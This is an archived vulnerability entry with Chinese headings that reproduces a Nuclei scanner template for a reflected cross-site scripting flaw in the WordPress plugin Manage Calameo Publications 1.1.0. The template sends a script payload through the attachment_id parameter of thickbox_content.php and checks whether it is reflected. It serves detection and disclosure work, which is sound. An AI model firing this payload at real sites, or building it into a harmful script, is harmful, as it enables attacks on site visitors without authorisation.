---
title: 'calameo-publications-xss: WordPress Manage Calameo Publications 1.1.0 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/calameo-publications-xss.yaml
biupoc_url: https://poc.biu.life/ti/pxd3gkonweF2d5uarRGQHZp40f72zEv3tKLPekeBE51NC4XV9QP0Tbwo_Gkm9gaRO3Z2IWYXac_pw-xalLcn3Cqy6Y9pE_OwHuW3H7kENoC3f8a4AII5fpFQubTNn2uhRKiAN3Yz6A
references:
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-manage-calameo-publications-by-athlon-cross-site-scripting-1-1-0/
- https://s4e.io/tools/wordpress-manage-calameo-publications-cross-site-scripting
- https://codevigilant.com/disclosure/wp-plugin-athlon-manage-calameo-publications-a3-cross-site-scripting-xss/
- https://wpscan.com/vulnerability/83343eb3-bb4c-4b82-adf6-745882f872cc/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/athlon-manage-calameo-publications/manage-calameo-publications-by-athlon-111-reflected-cross-site-scripting
- https://seguridadwp.es/vulnerabilidades-wp/2014/07/athlon-manage-xss-1-1-1-db514ae5
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/athlon-manage-calameo-publications
---

# calameo-publications-xss: WordPress Manage Calameo Publications 1.1.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pxd3gkonweF2d5uarRGQHZp40f72zEv3tKLPekeBE51NC4XV9QP0Tbwo_Gkm9gaRO3Z2IWYXac_pw-xalLcn3Cqy6Y9pE_OwHuW3H7kENoC3f8a4AII5fpFQubTNn2uhRKiAN3Yz6A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Manage Calameo Publications 1.1.0 is vulnerable to reflected cross-site scripting via thickbox_content.php and the attachment_id parameter.

## PoC

```yaml
id: calameo-publications-xss

info:
  name: WordPress Manage Calameo Publications 1.1.0 - Cross-Site Scripting
  author: DhiyaneshDK
  severity: medium
  description: |
    WordPress Manage Calameo Publications 1.1.0 is vulnerable to reflected cross-site scripting via  thickbox_content.php and the attachment_id parameter.
  reference:
    - https://codevigilant.com/disclosure/wp-plugin-athlon-manage-calameo-publications-a3-cross-site-scripting-xss/
    - https://wpscan.com/vulnerability/83343eb3-bb4c-4b82-adf6-745882f872cc
    - https://wordpress.org/plugins/athlon-manage-calameo-publications/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
  tags: wordpress,wp-plugin,xss,wp,wpscan,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/athlon-manage-calameo-publications/thickbox_content.php?attachment_id=id%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E%26"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'ath_upload_calameo_publication(id\"><script>alert(document.domain)</script>&)'

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ffc4f062f6948e696a5bb65eb4d1f847c8c41563c71ac5c0c5519b7959fc6ec3022100d56c634f44fff4dc754e8571338a523a7fd728f1184d18aa7c720b21e369b2a5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_calameo-publications-xss-wordpress-manage-calameo-publications-1-1-0-cross-site-scripting.yaml`](../../pocs/2025/2025_calameo-publications-xss-wordpress-manage-calameo-publications-1-1-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/calameo-publications-xss.yaml
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-manage-calameo-publications-by-athlon-cross-site-scripting-1-1-0/
- https://s4e.io/tools/wordpress-manage-calameo-publications-cross-site-scripting
- https://codevigilant.com/disclosure/wp-plugin-athlon-manage-calameo-publications-a3-cross-site-scripting-xss/
- https://wpscan.com/vulnerability/83343eb3-bb4c-4b82-adf6-745882f872cc/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/athlon-manage-calameo-publications/manage-calameo-publications-by-athlon-111-reflected-cross-site-scripting
- https://seguridadwp.es/vulnerabilidades-wp/2014/07/athlon-manage-xss-1-1-1-db514ae5
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/athlon-manage-calameo-publications
